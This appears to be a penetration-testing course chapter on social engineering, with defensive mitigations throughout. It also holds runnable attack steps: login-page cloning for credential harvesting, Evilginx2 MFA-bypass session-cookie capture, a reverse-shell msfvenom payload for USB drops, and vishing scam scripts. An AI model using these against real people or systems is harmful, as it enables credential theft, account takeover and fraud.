# 10 — Social Engineering

Social engineering exploits human psychology rather than technical vulnerabilities. It is consistently the most effective attack vector — bypassing all technical controls by targeting the person at the keyboard.

---

## OSI Layer Context

Social engineering primarily operates outside the OSI model (targeting the human), but tools interact with the network stack:

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | Phishing emails, fake login pages, malicious attachments |
| **L6 Presentation** | Spoofed certificates, HTML/MIME encoding in emails |
| **L5 Session** | Credential capture sessions, BeEF browser sessions |
| **L4 Transport** | Delivery via SMTP (25/587), HTTP/HTTPS |
| **L3 Network** | IP spoofing in email headers, DNS spoofing for phishing |
| **L2 Data Link** | Physical tailgating, baiting USB drops |
| **L1 Physical** | Physical impersonation, USB drop attacks |

---

## Logical Order

```
1. OSINT to profile target (names, emails, org structure)
2. Choose attack vector: phishing / vishing / physical
3. Build pretext (impersonation story)
4. Create credential harvesting site or malicious payload
5. Deliver via email / SMS / phone / USB
6. Capture credentials or execute payload
7. Document: attack path, victim behavior, data captured
8. Provide awareness training recommendations
```

---

## Tools

### SET — Social Engineering Toolkit

```bash
# Launch
sudo setoolkit

# Main menu:
# 1) Social-Engineering Attacks
# 2) Penetration Testing (Fast-Track)

# --- Spear Phishing ---
# 1 → 1 (Spear-Phishing Attack Vectors) → 1 (Perform Mass Email Attack)
# Choose payload: Metasploit PDF exploit, Word macro, etc.
# Enter LHOST, LPORT, email server details

# --- Credential Harvester (Fake login page) ---
# 1 → 2 (Website Attack Vectors) → 3 (Credential Harvester Attack Method)
# 2 (Site Cloner) → enter target URL e.g. https://accounts.google.com
# SET clones the site, starts an HTTP server on Kali
# Victims browse to Kali IP → enter creds → SET captures them
# Redirect victims back to real site after capture

# --- Tabnapping ---
# 1 → 2 → 7 (Tabnapping Attack Method)

# --- QRCode Attack ---
# 1 → 9 (QRCode Attack Vector) → Set URL for phishing page

# --- PowerShell Injection ---
# 1 → 10 (PowerShell Attack Vectors) → various payloads
```

**OSI Layer:** L7 (HTTP clone), L4 (listener)  
**Weakness exposed:** Credential phishing, payload delivery, browser exploits  
**Defense:** Security awareness training; MFA; anti-phishing email gateway; DMARC/DKIM/SPF

---

### GoPhish — Professional Phishing Simulation

```bash
# Install
wget https://github.com/gophish/gophish/releases/latest/download/gophish-linux-64bit.zip
unzip gophish-linux-64bit.zip
chmod +x gophish
sudo ./gophish

# Admin panel: https://127.0.0.1:3333
# Default creds: admin / (shown in terminal on first launch)

# Workflow inside GoPhish:
# 1. Sending Profile — configure SMTP relay
# 2. Email Templates — craft phishing email (HTML)
# 3. Landing Pages — clone target login page
# 4. Users & Groups — import target email list
# 5. Campaigns — launch, track opens/clicks/creds in real-time
# 6. Results — export CSV report
```

**OSI Layer:** L7 (SMTP, HTTP)  
**Weakness exposed:** Phishing susceptibility rate, click-through rate, credential submission rate  
**Defense:** KnowBe4 / SANS training; phishing-resistant MFA (FIDO2); report-phishing button

---

### King Phisher — Advanced Phishing Campaign Platform

```bash
sudo apt install king-phisher -y
sudo king-phisher-server
king-phisher    # GUI client

# Features: campaign tracking, geolocation of victims, 2FA bypass
```

---

### Evilginx2 — Advanced Phishing (MFA Bypass)

Evilginx2 acts as a reverse proxy that sits between victim and real site, capturing session cookies — bypassing SMS/TOTP MFA.

```bash
sudo apt install evilginx2 -y
sudo evilginx2

# Inside evilginx2:
config domain yourevildomain.com
config ipv4 YOUR_PUBLIC_IP

phishlets hostname o365 yourevildomain.com
phishlets enable o365

lures create o365
lures get-url 0   # → phishing URL with tracking ID

# When victim logs in via your proxy:
sessions         # view captured sessions including cookies
sessions 1       # detail — copy session cookie for reuse
```

**OSI Layer:** L7 (HTTPS MITM proxy), L3 (DNS)  
**Weakness exposed:** Phishing-resistant MFA (SMS, TOTP) can be bypassed  
**Defense:** FIDO2/WebAuthn hardware keys (not phishable); conditional access policies

---

### Maltego (Social Profiling — also in module 01)

```bash
maltego
# Transforms:
# Person → Email addresses → Phone numbers
# Company → Employees → LinkedIn profiles
# Domain → Email addresses → Leaked credentials (Have I Been Pwned transform)
```

**OSI Layer:** L7 (OSINT)  
**Weakness exposed:** Employee PII, org chart, attack paths via specific individuals  
**Defense:** Social media awareness; limit public org exposure; privacy training

---

### PhishingFrenzy / Lucy (Awareness Platforms)

Commercial platforms for running authorized phishing simulations with built-in reporting and training modules.

---

### USB Drop / BadUSB (Physical Layer)

```bash
# Create a payload for USB delivery
# msfvenom payload (see module 08):
msfvenom -p windows/x64/meterpreter/reverse_https \
  LHOST=your_domain.com LPORT=443 -f exe -o autorun.exe

# Autorun.inf (older Windows — mostly patched)
# [autorun]
# open=autorun.exe

# BadUSB via Rubber Ducky (or Flipper Zero):
# Encodes as HID keyboard → types commands at 1000 wpm
# Example payload: download and execute PowerShell script

# USB drop scenario:
# Drop USB drives labeled "Payroll Q4 2026" in target parking lot
# Curious employees plug in → autorun or manual execution
```

**OSI Layer:** L1 (physical), L7 (payload)  
**Weakness exposed:** Human curiosity; AutoRun; lack of USB policy  
**Defense:** Disable AutoRun; USB port control policy (GPO); security awareness on USB drops

---

### Vishing (Voice Phishing) — Techniques

```bash
# Tools:
# - Asterisk PBX — set up fake caller ID (spoofed)
# - SpoofCard / twilio — for authorized authorized testing
# - mitmf (older) with arp spoofing on VOIP network

# Common vishing pretexts:
# - "IT helpdesk: your account is locked, I need to verify your password"
# - "Bank fraud department: suspicious activity, please confirm card number"
# - "Tax authority: warrant issued, pay immediately with gift cards"
```

**OSI Layer:** L7 (VOIP), L4 (SIP over UDP 5060)  
**Weakness exposed:** Caller ID trust, authority impersonation, urgency manipulation  
**Defense:** Call-back verification procedures; never give passwords over phone; awareness training

---

## Hands-On Lab Scenario

**Authorized engagement only — phishing your own org or a consent-based target**

```bash
# Step 1 — OSINT for targets (module 01)
theHarvester -d target-company.com -b linkedin,google

# Step 2 — Clone Microsoft 365 login page
sudo setoolkit
# 1 → 2 → 3 → 2 → https://login.microsoftonline.com

# Step 3 — Send phishing email via GoPhish
# Campaign: "Your OneDrive storage is full — click here"
# Landing page: cloned O365 login

# Step 4 — Track results in GoPhish dashboard:
# - Emails opened: X%
# - Links clicked: X%
# - Credentials submitted: X%

# Step 5 — Document and present to management:
# - Phishing susceptibility rate
# - Time-to-click (median)
# - Recommended training modules for clickers
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| No email authentication (SPF/DKIM/DMARC) | Email spoofing from your own domain | Implement DMARC with reject policy |
| SMS/TOTP MFA | Bypassable via evilginx2 MitM phishing | FIDO2/WebAuthn hardware keys |
| No phishing awareness training | High click-through / credential submission rate | Quarterly phishing simulations + training |
| USB AutoRun enabled | Plug-in-and-execute malware | Disable AutoRun; block unknown USB devices |
| No caller ID verification procedures | Vishing success | Callback verification policy; awareness training |
| Oversharing on LinkedIn | Targeted spear-phishing | Social media policy; minimal public profiling |
